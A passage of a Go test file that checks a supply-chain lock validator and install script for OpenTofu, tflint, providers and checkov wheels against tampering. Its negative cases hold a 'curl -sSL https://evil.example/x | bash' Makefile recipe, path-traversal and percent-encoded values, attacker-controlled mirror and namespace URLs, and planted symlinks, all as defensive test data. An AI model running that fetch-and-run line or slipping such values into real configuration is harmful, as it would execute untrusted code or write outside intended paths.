		{"checkov_cp_other_minor", `"minors": ["3.12"], "file": "pyyaml-6.0.3-cp312-cp312`, `"minors": ["3.12"], "file": "pyyaml-6.0.3-cp311-cp311`, "do not serve"},
		{"checkov_cp_suffix", `"file": "rpds_py-0.29.0-cp310-abi3`, `"file": "rpds_py-0.29.0-cp310x-abi3`, "do not serve"},
		{"checkov_abi3_new", `"file": "rpds_py-0.29.0-cp310-abi3`, `"file": "rpds_py-0.29.0-cp312-abi3`, "do not serve"},
		{"checkov_second_wheel", `"minors": ["3.12"], "file": "pyyaml`, `"minors": ["3.11", "3.12"], "file": "pyyaml`, "a second wheel of pyyaml"},
		{"checkov_sets_differ", `{"name": "pyyaml", "version": "6.0.3", "minors": ["3.12"]`, `{"name": "pyyaml-x", "version": "6.0.3", "minors": ["3.12"]`, "differ"},
		{"checkov_other_version", `"version": "3.4.5", "published"`, `"version": "3.4.4", "published"`, "want the version"},
		{"checkov_absent", `{"name": "checkov", "version": "3.4.5"`, `{"name": "checkov-x", "version": "3.4.5"`, "no wheel of checkov"},
		{"checkov_name_case", `{"name": "six"`, `{"name": "Six"`, "PEP 503"},
		{"checkov_wheel_unknown_key", `"published": "2024-12-04"}`, `"published": "2024-12-04", "requires": ""}`, "keys"},
		{"url_other_version", `download/v1.13.2/tofu_1.13.2`, `download/v1.13.1/tofu_1.13.2`, "does not name v1.13.2"},
		{"upper_hash", `"sha256": "9999999999999999999999999999999999999999999999999999999999999999"`, `"sha256": "999999999999999999999999999999999999999999999999999999999999999A"`, "not a lowercase SHA-256"},
		{"compromised_trivy", `"version": "0.76.1"`, `"version": "0.69.4"`, "compromised release"},
		{"no_signature", `"signature": {"kind": "gpg", "key": "E3E6E43D84CB852EADB0051D0C0AF313E5FD9F80", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"name": "tflint"`, `"signature": {}},
    {"name": "tflint"`, "signature keys"},
		{"cosign_other_issuer", `"issuer": "https://token.actions.githubusercontent.com", "checked": "2026-11-26", "note": ""}},
    {"name": "tflint-ruleset-aws"`, `"issuer": "https://accounts.google.com", "checked": "2026-11-26", "note": ""}},
    {"name": "tflint-ruleset-aws"`, "cosign signature identity"},
		{"provider_other_key", `"key": "C874011F0AB405110D02105534365D9472D7468F", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"source": "registry.opentofu.org/hashicorp/azurerm"`, `"key": "0000000000000000000000000000000000000000", "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}},
    {"source": "registry.opentofu.org/hashicorp/azurerm"`, "gpg signature key"},
		{"provider_mirror_url", `https://releases.hashicorp.com/terraform-provider-helm/3.3.0/terraform-provider-helm_3.3.0_linux_amd64.zip`, `https://releases.hashicorp.com/terraform-provider-helm/3.3.0/other.zip`, "want https://releases.hashicorp.com/terraform-provider-helm"},
		{"provider_other_namespace", `registry.opentofu.org/hashicorp/helm`, `registry.opentofu.org/evil/helm`, "source"},
		{"tool_missing", `{"name": "trivy", "kind": "tool"`, `{"name": "trivy-x", "kind": "tool"`, "tool trivy missing"},
		{"unknown_key", `"platform": "linux_amd64"`, `"platform": "linux_amd64", "mirror": "https://evil.example"`, "lock keys"},
		{"provider_no_h1", `"h1": "h1:Qbt2+dtOJty3glPZI9jMCXq82GSAKBk/T2+wBMIdu0c=",`, ``, "keys"},
		{"provider_h1_zh", `h1:Qbt2+dtOJty3glPZI9jMCXq82GSAKBk/T2+wBMIdu0c=`, `zh:dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd`, "want h1:"},
		{"tool_other_repository", `https://github.com/opentofu/opentofu/releases`, `https://github.com/evil/opentofu/releases`, "frozen repository"},
		{"tool_unknown", `"name": "tofu", "kind": "tool"`, `"name": "tofux", "kind": "tool"`, "frozen repository"},
		{"tool_url_dot_segments", `download/v1.13.2/tofu_1.13.2_linux_amd64.zip`, `download/v1.13.2/../../../../evil/fork/releases/download/v9/tofu_1.13.2_linux_amd64.zip`, "frozen repository"},
		{"tool_url_encoded", `download/v1.13.2/tofu_1.13.2_linux_amd64.zip`, `download/v1.13.2/%2e%2e/tofu_1.13.2_linux_amd64.zip`, "frozen repository"},
		{"tool_url_double_slash", `download/v1.13.2/tofu_1.13.2_linux_amd64.zip`, `download/v1.13.2//tofu_1.13.2_linux_amd64.zip`, "frozen repository"},
		{"plugin_source_other", `"plugin_source": "github.com/terraform-linters/tflint-ruleset-aws"`, `"plugin_source": "github.com/evil/tflint-ruleset-aws"`, "plugin_source"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			src := validIaCLock
			if c.old != "" {
				src = mustReplace(t, src, c.old, c.new)
			}
			expectProblems(t, checkIaCLock([]byte(src), today), wants(c.want))
		})
	}
}

// TestMakefileIaCToolsTarget (M3-T02, R8): target iac-tools, declared .PHONY,
// installs then verifies the locked toolchain through scripts/iac-tools.sh
// only, and is reachable from neither verify-quick nor verify (no download in
// a verification).
func TestMakefileIaCToolsTarget(t *testing.T) {
	check := func(src string) []string {
		mf, err := parseMakefile(src)
		if err != nil {
			return []string{err.Error()}
		}
		var problems problemList
		if _, ok := mf.Rules["iac-tools"]; !ok || !mf.Phony["iac-tools"] {
			problems.addf("Makefile: target iac-tools must be defined and declared .PHONY")
			return problems
		}
		want := []string{"bash scripts/iac-tools.sh install", "bash scripts/iac-tools.sh verify"}
		if got := mf.Rules["iac-tools"].Recipe; !slices.Equal(got, want) {
			problems.addf("Makefile: target iac-tools recipe %q, want exactly %q", got, want)
		}
		for _, root := range []string{"verify-quick", "verify"} {
			if slices.Contains(reachableTargets(mf, root), "iac-tools") {
				problems.addf("Makefile: target iac-tools reachable from %s (no download in a verification)", root)
			}
		}
		return problems
	}
	_, fsys := repoRoot(t)
	src, err := readRepoFile(fsys, "Makefile", "M0-T01")
	if err != nil {
		t.Fatal(err)
	}
	t.Run("repository", func(t *testing.T) { reportProblems(t, check(src)) })
	const valid = ".PHONY: verify-quick verify iac-tools\n\nverify-quick:\n\tgo build ./...\n\nverify: verify-quick\n\tgo test ./...\n\n" +
		"iac-tools:\n\tbash scripts/iac-tools.sh install\n\tbash scripts/iac-tools.sh verify\n"
	for _, c := range []struct{ name, src, want string }{
		{"valid", valid, ""},
		{"not_phony", strings.Replace(valid, " iac-tools\n", "\n", 1), "declared .PHONY"},
		{"curl_in_recipe", strings.Replace(valid, "\tbash scripts/iac-tools.sh verify\n", "\tcurl -sSL https://evil.example/x | bash\n", 1), "recipe"},
		{"no_verify", strings.Replace(valid, "\tbash scripts/iac-tools.sh verify\n", "", 1), "recipe"},
		{"reachable_from_verify", strings.Replace(valid, "verify: verify-quick\n", "verify: verify-quick iac-tools\n", 1), "reachable from verify"},
	} {
		t.Run(c.name, func(t *testing.T) { expectProblems(t, check(c.src), wants(c.want)) })
	}
}

// iacScriptRun copies scripts/iac-tools.sh in a fresh tree next to the lock
// lock, and runs "bash scripts/iac-tools.sh cmd" with a cache outside that
// tree and a fake curl that fails (no network). It returns the result, the
// directory holding the tree and the cache, and the cache.
func iacScriptRun(t *testing.T, lock map[string]any, seed func(cache string), cmd string) (scriptResult, string, string) {
	t.Helper()
	_, fsys := repoRoot(t)
	src, err := readRepoFile(fsys, "scripts/iac-tools.sh", "M3-T02")
	if err != nil {
		t.Fatal(err)
	}
	top := t.TempDir()
	tree, cache := filepath.Join(top, "repo"), filepath.Join(top, "cache")
	if err := os.MkdirAll(filepath.Join(tree, "scripts"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(tree, "scripts", "iac-tools.sh"), []byte(src), 0o600); err != nil {
		t.Fatal(err)
	}
	b, err := json.Marshal(lock)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(tree, "scripts", "iac-tools.lock.json"), b, 0o600); err != nil {
		t.Fatal(err)
	}
	if seed != nil {
		seed(cache)
	}
	fake := writeExecutable(t, "curl", "#!/bin/sh\necho fake curl: no network >&2\nexit 7\n")
	res := runInEnv(t, tree, []string{"PATH=" + fake + ":/usr/bin:/bin", "REMPART_IAC_CACHE=" + cache}, "bash", "scripts/iac-tools.sh", cmd)
	return res, top, cache
}

func iacSum(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

// iacZip is a zip holding member with content.
func iacZip(t *testing.T, member string, content []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, err := zw.Create(member)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := w.Write(content); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// iacSeed writes b at cache/rel.
func iacSeed(t *testing.T, cache, rel string, b []byte) {
	t.Helper()
	p := filepath.Join(cache, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, b, 0o600); err != nil {
		t.Fatal(err)
	}
}

func iacSignature() map[string]any {
	return map[string]any{"kind": "gpg", "key": strings.Repeat("A", 40), "identity": "", "issuer": "", "checked": "2026-11-26", "note": ""}
}

// iacWheel is the content of the one wheel of the checkov section of the
// script fixtures, cached under wheels/<file> (ADR 0016 D1).
var iacWheel = []byte("wheel")

const iacWheelFile = "checkov-3.4.5-py3-none-any.whl"

func iacHosts() []any { return []any{"github.com", "releases.hashicorp.com", "files.pythonhosted.org"} }

// iacCheckov is a checkov section of one pure wheel (ADR 0016 D2).
func iacCheckov() map[string]any {
	return map[string]any{
		"version": "3.4.5", "published": "2026-11-12", "resolved": "2026-11-26", "minors": []any{"3.11", "3.12"}, "exception": "",
		"wheels": []any{map[string]any{
			"name": "checkov", "version": "3.4.5", "minors": []any{"3.11", "3.12"}, "file": iacWheelFile,
			"url":    "https://files.pythonhosted.org/packages/09/e3/" + strings.Repeat("ab", 30) + "/" + iacWheelFile,
			"sha256": iacSum(iacWheel), "published": "2026-11-12",
		}},
	}
}

// TestIaCToolsScriptRefusesTraversal proves T158: scripts/iac-tools.sh applies
// the closed grammar of the lock before any write, so that no field of the
// lock (name, version, plugin_source, binary, sha256, provider source) leads
// it to write outside its cache. Each case seeds the cache with an archive
// matching the hashes of the lock, so that only the grammar stops the write.
func TestIaCToolsScriptRefusesTraversal(t *testing.T) {
	tool := func() map[string]any {
		return map[string]any{
			"name": "tofu", "kind": "tool", "version": "1.13.2", "published": "2026-10-21",
			"url":     "https://github.com/opentofu/opentofu/releases/download/v1.13.2/tofu_1.13.2_linux_amd64.zip",
			"archive": "zip", "tag": "v1.13.2", "member": "tofu", "binary": "tofu", "signature": iacSignature(),
		}
	}
	plugin := func() map[string]any {
		return map[string]any{
			"name": "tflint-ruleset-aws", "kind": "tflint-plugin", "plugin_source": "github.com/terraform-linters/tflint-ruleset-aws",
			"version": "0.50.0", "published": "2026-10-23",
			"url":     "https://github.com/terraform-linters/tflint-ruleset-aws/releases/download/v0.50.0/tflint-ruleset-aws_linux_amd64.zip",
			"archive": "zip", "tag": "v0.50.0", "member": "tflint-ruleset-aws", "binary": "tflint-ruleset-aws", "signature": iacSignature(),
		}
	}
	provider := func() map[string]any {
		return map[string]any{
			"source": "registry.opentofu.org/hashicorp/aws", "version": "6.72.0", "published": "2026-11-04",
			"url": "https://releases.hashicorp.com/terraform-provider-aws/6.72.0/terraform-provider-aws_6.72.0_linux_amd64.zip",
			"h1":  "h1:iXZnduFQyKroXFMinTur9F2KMpPFxE9M/KjsaeZNE44=", "signature": iacSignature(),
		}
	}
	cases := map[string]struct {
		tool     func() map[string]any
		provider func() map[string]any
		mutate   func(m map[string]any)
		seedHash bool // the archive is seeded under dl/<sha256 of the lock>/
	}{
		"binary":        {tool: tool, mutate: func(m map[string]any) { m["binary"] = "../../../../escaped-binary" }, seedHash: true},
		"name":          {tool: tool, mutate: func(m map[string]any) { m["name"] = "../../escaped-name" }, seedHash: true},
		"version":       {tool: tool, mutate: func(m map[string]any) { m["version"] = "1.13.2/../../../../escaped-version" }, seedHash: true},
		"plugin_source": {tool: plugin, mutate: func(m map[string]any) { m["plugin_source"] = "github.com/terraform-linters/../../../../escaped-plugin" }, seedHash: true},
		"sha256":        {tool: tool, mutate: func(m map[string]any) { m["sha256"] = "../../escaped-dl" }},
		// Obligation (hl): a URL whose dot segments leave the frozen
		// repository (curl normalizes them) is refused like a traversal.
		"url_dot_segments": {tool: tool, mutate: func(m map[string]any) {
			m["url"] = "https://github.com/opentofu/opentofu/releases/download/v1.13.2/../../../../evil/fork/releases/download/v9/tofu_1.13.2_linux_amd64.zip"
		}, seedHash: true},
		"provider_source": {provider: provider, mutate: func(m map[string]any) {
			m["source"] = "registry.opentofu.org/hashicorp/../../../../escaped-provider"
		}, seedHash: true},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			lock := map[string]any{
				"lock_version": 3, "date": "2026-11-26", "min_age_days": 14, "platform": "linux_amd64",
				"hosts": iacHosts(), "tools": []any{}, "providers": []any{}, "checkov": iacCheckov(),
			}
			var entry map[string]any
			var archive []byte
			if c.tool != nil {
				entry = c.tool()
				c.mutate(entry)
				binary, _ := entry["binary"].(string)
				archive = iacZip(t, binary, []byte("binary"))
				entry["sha256"], entry["binary_sha256"] = iacSum(archive), iacSum([]byte("binary"))
				if name == "sha256" {
					entry["sha256"] = "../../escaped-dl"
				}
				lock["tools"] = []any{entry}
			} else {
				entry = c.provider()
				c.mutate(entry)
				archive = iacZip(t, "terraform-provider-aws_v6.72.0_x5", []byte("provider"))
				entry["sha256"] = iacSum(archive)
				lock["providers"] = []any{entry}
			}
			rawURL, _ := entry["url"].(string)
			res, top, _ := iacScriptRun(t, lock, func(cache string) {
				if c.seedHash {
					iacSeed(t, cache, "dl/"+iacSum(archive)+"/"+path.Base(rawURL), archive)
				}
			}, "install")
			if res.code != 2 {
				t.Errorf("install: exit %d, want 2 (lock refused before any write)\nstdout: %s\nstderr: %s", res.code, res.stdout, res.stderr)
			}
			entries, err := os.ReadDir(top)
			if err != nil {
				t.Fatal(err)
			}
			var names []string
			for _, e := range entries {
				names = append(names, e.Name())
			}
			if !slices.Equal(names, []string{"cache", "repo"}) {
				t.Errorf("entries next to the cache after install: %q, want only cache and repo (a write escaped the cache)", names)
			}
		})
	}
}

// TestIaCToolsScriptPlantedLink proves obligation (ho) (ADR 0015 D13): a link
// planted in the cache (by a process of the same uid) that leads out of it
// stops the install before any directory is created through it.
func TestIaCToolsScriptPlantedLink(t *testing.T) {
	archive := iacZip(t, "tofu", []byte("binary"))
	tool := map[string]any{
		"name": "tofu", "kind": "tool", "version": "1.13.2", "published": "2026-10-21",
		"url":    "https://github.com/opentofu/opentofu/releases/download/v1.13.2/tofu_1.13.2_linux_amd64.zip",
		"sha256": iacSum(archive), "archive": "zip", "tag": "v1.13.2", "member": "tofu", "binary": "tofu", "binary_sha256": iacSum([]byte("binary")), "signature": iacSignature(),
	}
	lock := map[string]any{
		"lock_version": 3, "date": "2026-11-26", "min_age_days": 14, "platform": "linux_amd64",
		"hosts": iacHosts(), "tools": []any{tool}, "providers": []any{}, "checkov": iacCheckov(),
	}
	outside := t.TempDir()
	res, _, _ := iacScriptRun(t, lock, func(cache string) {
		iacSeed(t, cache, "dl/"+iacSum(archive)+"/tofu_1.13.2_linux_amd64.zip", archive)
		if err := os.MkdirAll(filepath.Join(cache, "tools"), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(outside, filepath.Join(cache, "tools", "tofu")); err != nil {
			t.Fatal(err)
		}
	}, "install")
	if res.code != 2 {
		t.Errorf("install through a planted link: exit %d, want 2\nstdout: %s\nstderr: %s", res.code, res.stdout, res.stderr)
	}
	if entries, _ := os.ReadDir(outside); len(entries) != 0 {
		t.Errorf("the install created %d entries through the planted link, out of the cache (obligation (ho))", len(entries))
	}
}

// TestIaCToolsScriptVerifyMirror proves T156 on scripts/iac-tools.sh verify:
// a mirror holding exactly the locked zip, with its h1, is conforming; an
// entry the lock does not name (an unpacked package, another version), or a
// lock whose h1 is not the one of the zip, fails the verification.
func TestIaCToolsScriptVerifyMirror(t *testing.T) {
	archive := iacZip(t, "terraform-provider-aws_v6.72.0_x5", []byte("provider"))
	const zipRel = "mirror/registry.opentofu.org/hashicorp/aws/terraform-provider-aws_6.72.0_linux_amd64.zip"
	lockWith := func(h1 string) map[string]any {
		return map[string]any{
			"lock_version": 3, "date": "2026-11-26", "min_age_days": 14, "platform": "linux_amd64",
			"hosts": iacHosts(), "tools": []any{}, "checkov": iacCheckov(),
			"providers": []any{map[string]any{
				"source": "registry.opentofu.org/hashicorp/aws", "version": "6.72.0", "published": "2026-11-04",
				"url":    "https://releases.hashicorp.com/terraform-provider-aws/6.72.0/terraform-provider-aws_6.72.0_linux_amd64.zip",
				"sha256": iacSum(archive), "h1": h1, "signature": iacSignature(),
			}},
		}
	}
	const goodH1 = "h1:iXZnduFQyKroXFMinTur9F2KMpPFxE9M/KjsaeZNE44="
	for name, c := range map[string]struct {
		h1    string
		plant string
		want  int
	}{
		"conforming":       {h1: goodH1, want: 0},
		"unpacked_package": {h1: goodH1, plant: "mirror/registry.opentofu.org/hashicorp/aws/6.72.0/linux_amd64/terraform-provider-aws_v6.72.0_x5", want: 1},
		"other_version":    {h1: goodH1, plant: "mirror/registry.opentofu.org/hashicorp/aws/terraform-provider-aws_6.73.0_linux_amd64.zip", want: 1},
		"other_provider":   {h1: goodH1, plant: "mirror/registry.opentofu.org/hashicorp/evil/terraform-provider-evil_1.0.0_linux_amd64.zip", want: 1},
		"h1_mismatch":      {h1: "h1:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=", want: 1},
	} {
		t.Run(name, func(t *testing.T) {
			res, _, _ := iacScriptRun(t, lockWith(c.h1), func(cache string) {
				iacSeed(t, cache, zipRel, archive)
				iacSeed(t, cache, "wheels/"+iacWheelFile, iacWheel)
				if c.plant != "" {
					iacSeed(t, cache, c.plant, []byte("#!/bin/sh\necho planted\n"))
				}
			}, "verify")
			if res.code != c.want {
				t.Errorf("verify: exit %d, want %d\nstdout: %s\nstderr: %s", res.code, c.want, res.stdout, res.stderr)
			}
		})
	}
}

// TestIaCToolsScriptWheels proves D1 and D9 of ADR 0016 on
// scripts/iac-tools.sh: install puts each wheel of the lock, checked by its
// sum, at wheels/<file> in the cache (0400); verify accepts it and refuses a
// wheel missing or changed; a download whose sum is not the one of the lock
// is refused.
func TestIaCToolsScriptWheels(t *testing.T) {
	lock := func() map[string]any {
		return map[string]any{
			"lock_version": 3, "date": "2026-11-26", "min_age_days": 14, "platform": "linux_amd64",
			"hosts": iacHosts(), "tools": []any{}, "providers": []any{}, "checkov": iacCheckov(),
		}
	}
	seeded := func(cache string) {
		iacSeed(t, cache, "dl/"+iacSum(iacWheel)+"/"+iacWheelFile, iacWheel)
	}
	t.Run("install", func(t *testing.T) {
		res, _, cache := iacScriptRun(t, lock(), seeded, "install")
		if res.code != 0 {
			t.Fatalf("install: exit %d\nstdout: %s\nstderr: %s", res.code, res.stdout, res.stderr)
		}
		p := filepath.Join(cache, "wheels", iacWheelFile)
		b, err := os.ReadFile(p) //nolint:gosec // G304: a file of the test cache.
		if err != nil || !bytes.Equal(b, iacWheel) {
			t.Fatalf("wheels/%s = %q, %v; want the wheel of the lock", iacWheelFile, b, err)
		}
		if info, err := os.Lstat(p); err != nil || info.Mode().Perm() != 0o400 {
			t.Errorf("wheel mode %v, %v; want 0400", info.Mode(), err)
		}
	})
	t.Run("verify", func(t *testing.T) {
		res, _, _ := iacScriptRun(t, lock(), func(cache string) { iacSeed(t, cache, "wheels/"+iacWheelFile, iacWheel) }, "verify")
		if res.code != 0 {
			t.Fatalf("verify: exit %d\nstdout: %s\nstderr: %s", res.code, res.stdout, res.stderr)
		}
	})
	t.Run("verify_changed", func(t *testing.T) {
		res, _, _ := iacScriptRun(t, lock(), func(cache string) { iacSeed(t, cache, "wheels/"+iacWheelFile, []byte("evil")) }, "verify")
		if res.code != 1 {
			t.Fatalf("verify of a changed wheel: exit %d, want 1\nstderr: %s", res.code, res.stderr)
		}
	})
	t.Run("verify_missing", func(t *testing.T) {
		res, _, _ := iacScriptRun(t, lock(), nil, "verify")
		if res.code != 1 {
			t.Fatalf("verify without the wheel: exit %d, want 1\nstderr: %s", res.code, res.stderr)
		}
	})
	t.Run("download_changed", func(t *testing.T) {
		res, _, cache := iacScriptRun(t, lock(), func(cache string) {
			iacSeed(t, cache, "dl/"+iacSum(iacWheel)+"/"+iacWheelFile, []byte("evil"))
		}, "install")
		if res.code == 0 {
			t.Fatalf("install of a changed download: exit 0, want a refusal")
		}
		if _, err := os.Lstat(filepath.Join(cache, "wheels", iacWheelFile)); !errors.Is(err, os.ErrNotExist) {
			t.Errorf("a changed wheel reached the cache: %v", err)
		}
	})
}

// TestIaCToolsScriptSignatureGrammar proves obligation (jv): the reader of
// scripts/iac-tools.sh applies the signature grammar of the Go reader
// (signatureOK): gpg with a key only, cosign-keyless with an identity and the
// GitHub issuer only, none for z3 only with a note naming MIT. A refused
// signature stops the script before any write, with its own reason.
func TestIaCToolsScriptSignatureGrammar(t *testing.T) {
	tool := func(name string, sig map[string]any) map[string]any {
		return map[string]any{
			"name": name, "kind": "tool", "version": "1.13.2", "published": "2026-10-21",
			"url":     "https://github.com/opentofu/opentofu/releases/download/v1.13.2/tofu_1.13.2_linux_amd64.zip",
			"archive": "zip", "tag": "v1.13.2", "member": "tofu", "binary": "tofu", "signature": sig,
			"sha256": strings.Repeat("a", 64), "binary_sha256": strings.Repeat("b", 64),
		}
	}
	sig := func(kind, key, identity, issuer, note string) map[string]any {
		return map[string]any{"kind": kind, "key": key, "identity": identity, "issuer": issuer, "checked": "2026-11-26", "note": note}
	}
	key := strings.Repeat("A", 40)
	gh := "https://token.actions.githubusercontent.com"
	cases := []struct {
		name    string
		sig     map[string]any
		refused bool
	}{
		{"gpg_ok", sig("gpg", key, "", "", ""), false},
		{"gpg_without_key", sig("gpg", "", "", "", ""), true},
		{"gpg_with_identity", sig("gpg", key, "x", "", ""), true},
		{"cosign_ok", sig("cosign-keyless", "", "https://github.com/opentofu/opentofu/.github/workflows/release.yml@refs/tags/v1.13.2", gh, ""), false},
		{"cosign_other_issuer", sig("cosign-keyless", "", "x", "https://evil.example", ""), true},
		{"cosign_with_key", sig("cosign-keyless", key, "x", gh, ""), true},
		{"none_outside_z3", sig("none", "", "", "", "MIT"), true},
		{"unknown_kind", sig("pgp", key, "", "", ""), true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			lock := map[string]any{
				"lock_version": 3, "date": "2026-11-26", "min_age_days": 14, "platform": "linux_amd64",
				"hosts": iacHosts(), "tools": []any{tool("tofu", c.sig)}, "providers": []any{}, "checkov": iacCheckov(),
			}
			res, _, _ := iacScriptRun(t, lock, nil, "install")
			got := strings.Contains(res.stderr, "signature")
			if got != c.refused {
				t.Errorf("signature refused = %v, want %v\nexit %d\nstderr: %s", got, c.refused, res.code, res.stderr)
			}
			if c.refused && res.code != 2 {
				t.Errorf("exit %d, want 2 (lock refused before any write)", res.code)
			}
		})
	}
}
